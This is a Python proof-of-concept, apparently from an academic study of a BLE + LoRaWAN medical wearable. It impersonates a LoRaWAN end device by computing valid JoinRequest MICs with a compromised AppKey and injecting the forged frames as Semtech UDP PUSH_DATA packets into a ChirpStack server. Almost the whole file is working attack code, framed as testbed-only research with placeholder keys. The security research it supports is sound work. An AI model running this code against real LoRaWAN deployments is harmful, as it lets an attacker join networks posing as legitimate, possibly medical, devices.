#!/usr/bin/env python3
"""
LoRaWAN Device Impersonation Attack — Proof of Concept
=======================================================
Part of: Cross-Layer Threat Modeling of a BLE + LoRaWAN Medical IoT Wearable

Attack : If an attacker obtains the AppKey (e.g. via BLE provisioning
         compromise or firmware extraction), they can impersonate the
         legitimate end device and receive a valid JoinAccept.
Target : Own testbed (RAK4630 + SenseCAP M2 + ChirpStack)

This script demonstrates the CROSS-LAYER attack chain:
  BLE attack -> AppKey exposed -> LoRaWAN impersonation -> full network access

ETHICAL NOTE: Authorized testbed only. Never use on systems you do not own.

>>> BEFORE RUNNING: fill in the CONFIGURATION block below with the values
    of YOUR OWN testbed. Never commit real keys or identifiers to a public repo.
"""

import socket
import struct
import json
import base64
import random
import time
from Crypto.Hash import CMAC
from Crypto.Cipher import AES

# ============================================================
# CONFIGURATION  — fill in with YOUR OWN testbed values
# ============================================================
CHIRPSTACK_HOST = "YOUR_SERVER_IP"          # e.g. "127.0.0.1" or your gateway/NS IP
CHIRPSTACK_UDP  = 1700

# Gateway EUI (8 bytes, hex) — REPLACE with your gateway's EUI
GATEWAY_EUI = bytes.fromhex("0000000000000000")

# Device identifiers — REPLACE with your device's values
JOIN_EUI = bytes.fromhex("0000000000000000")
DEV_EUI  = bytes.fromhex("0000000000000000")

# AppKey — the root key. In this attack scenario it is assumed already
# obtained via a compromised BLE provisioning channel or firmware extraction.
# REPLACE with your own device key. NEVER commit a real AppKey to a public repo.
APP_KEY = bytes.fromhex("00000000000000000000000000000000")

# RF parameters (EU868)
FREQUENCY = 868.1
SF_BW     = "SF7BW125"
RSSI      = -105
SNR       = 11.0

# ============================================================
# MIC CALCULATION — LoRaWAN 1.0.x specification
# ============================================================

def compute_join_request_mic(app_key, join_eui, dev_eui, dev_nonce):
    """
    Compute the 4-byte MIC for a LoRaWAN JoinRequest.
    Spec: MIC = aes128_cmac(AppKey, MHDR | JoinEUI(LE) | DevEUI(LE) | DevNonce(LE))
    """
    mhdr         = bytes([0x00])
    join_eui_le  = join_eui[::-1]
    dev_eui_le   = dev_eui[::-1]
    nonce_bytes  = struct.pack("<H", dev_nonce)

    msg = mhdr + join_eui_le + dev_eui_le + nonce_bytes

    cmac = CMAC.new(app_key, ciphermod=AES)
    cmac.update(msg)
    return cmac.digest()[:4]


def build_join_request_frame(join_eui, dev_eui, dev_nonce, mic):
    """Build raw 23-byte JoinRequest PHY frame."""
    mhdr        = bytes([0x00])
    join_eui_le = join_eui[::-1]
    dev_eui_le  = dev_eui[::-1]
    nonce_bytes = struct.pack("<H", dev_nonce)
    return mhdr + join_eui_le + dev_eui_le + nonce_bytes + mic


def build_udp_push_data(gateway_eui, phy_bytes, freq, datr, rssi, snr):
    """Wrap frame in Semtech UDP Packet Forwarder PUSH_DATA packet."""
    data_b64 = base64.b64encode(phy_bytes).decode()
    rxpk_json = json.dumps({
        "rxpk": [{
            "time" : time.strftime("%Y-%m-%dT%H:%M:%S.000000Z", time.gmtime()),
            "tmst" : random.randint(1_000_000, 4_000_000_000),
            "freq" : freq,
            "chan" : 0,
            "rfch" : 1,
            "stat" : 1,
            "modu" : "LORA",
            "datr" : datr,
            "codr" : "4/5",
            "lsnr" : snr,
            "rssi" : rssi,
            "size" : len(phy_bytes),
            "data" : data_b64
        }]
    }).encode()

    header = (
        bytes([0x02])       +
        random.randbytes(2) +
        bytes([0x00])       +
        gateway_eui
    )
    return header + rxpk_json


def send_impersonation_attempt(dev_nonce, label=""):
    """
    Send a valid JoinRequest signed with the real AppKey.
    ChirpStack should accept this as if it came from the real device.
    """
    # Compute valid MIC using AppKey
    mic = compute_join_request_mic(APP_KEY, JOIN_EUI, DEV_EUI, dev_nonce)

    # Build frame and UDP packet
    frame  = build_join_request_frame(JOIN_EUI, DEV_EUI, dev_nonce, mic)
    packet = build_udp_push_data(
        GATEWAY_EUI, frame, FREQUENCY, SF_BW, RSSI, SNR
    )

    print(f"\n{'-' * 60}")
    print(f"  [IMPERSONATION] {label}")
    print(f"  DevNonce   : {dev_nonce} (0x{dev_nonce:04X})")
    print(f"  MIC        : {list(mic)}  (computed with AppKey)")
    print(f"  PHY frame  : {frame.hex()}  ({len(frame)} bytes)")

    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(3)
        s.sendto(packet, (CHIRPSTACK_HOST, CHIRPSTACK_UDP))
        print(f"  Sent UDP   -> {CHIRPSTACK_HOST}:{CHIRPSTACK_UDP}")
        try:
            resp, _ = s.recvfrom(64)
            if len(resp) >= 4 and resp[3] == 0x01:
                print("  PUSH_ACK   -> Gateway accepted")
                print("  >>> Now check ChirpStack for JoinAccept!")
            else:
                print(f"  Response   -> {resp.hex()}")
        except socket.timeout:
            print("  TIMEOUT    -> Check ChirpStack frames anyway.")

    print(f"  -> CHECK: ChirpStack -> Device -> LoRaWAN frames")


# ============================================================
# MAIN — IMPERSONATION ATTACK
# ============================================================

def run_impersonation_attack():
    print("=" * 60)
    print("  LoRaWAN Device Impersonation Attack — PoC")
    print("  Demonstrates the BLE -> LoRaWAN cross-layer chain")
    print("=" * 60)
    print()
    print("  Attack scenario:")
    print("  1. Attacker obtained AppKey via BLE provisioning attack")
    print("  2. Attacker now generates valid JoinRequests with fresh nonces")
    print("  3. Server cannot distinguish attacker from real device")
    print()
    print(f"  DevEUI   : {DEV_EUI.hex()}")
    print(f"  JoinEUI  : {JOIN_EUI.hex()}")
    print(f"  AppKey   : (loaded from config)  (obtained via BLE attack)")

    # Generate fresh DevNonces (not previously used)
    fresh_nonce_1 = random.randint(40000, 55000)
    fresh_nonce_2 = random.randint(55001, 65000)

    print(f"\n  Fresh nonces to try: {fresh_nonce_1}, {fresh_nonce_2}")
    print("  (Previously used nonces would be rejected — using new ones)")

    # Attempt 1 — fresh nonce, valid MIC
    send_impersonation_attempt(
        dev_nonce=fresh_nonce_1,
        label=f"Fresh DevNonce {fresh_nonce_1} + valid MIC (AppKey-signed)"
    )

    time.sleep(4)   # Wait for server to process first attempt

    # Attempt 2 — second fresh nonce
    send_impersonation_attempt(
        dev_nonce=fresh_nonce_2,
        label=f"Fresh DevNonce {fresh_nonce_2} + valid MIC (AppKey-signed)"
    )

    print()
    print("=" * 60)
    print("  EXPECTED OUTCOME:")
    print("  If ChirpStack shows JoinAccept -> impersonation SUCCEEDED")
    print("  The attacker is now joined to the network as the real device.")
    print()
    print("  This proves: AppKey compromise = complete LoRaWAN security loss")
    print("  Which is the consequence of the BLE provisioning attack (Sec IV)")
    print("=" * 60)
    print()
    print("  PAPER CONTRIBUTION:")
    print("  This experiment completes the cross-layer attack chain:")
    print("  BLE (Just Works) -> AppKey exposed -> LoRaWAN impersonation")
    print("  A finding that single-protocol studies cannot demonstrate.")
    print("=" * 60)


if __name__ == "__main__":
    run_impersonation_attack()
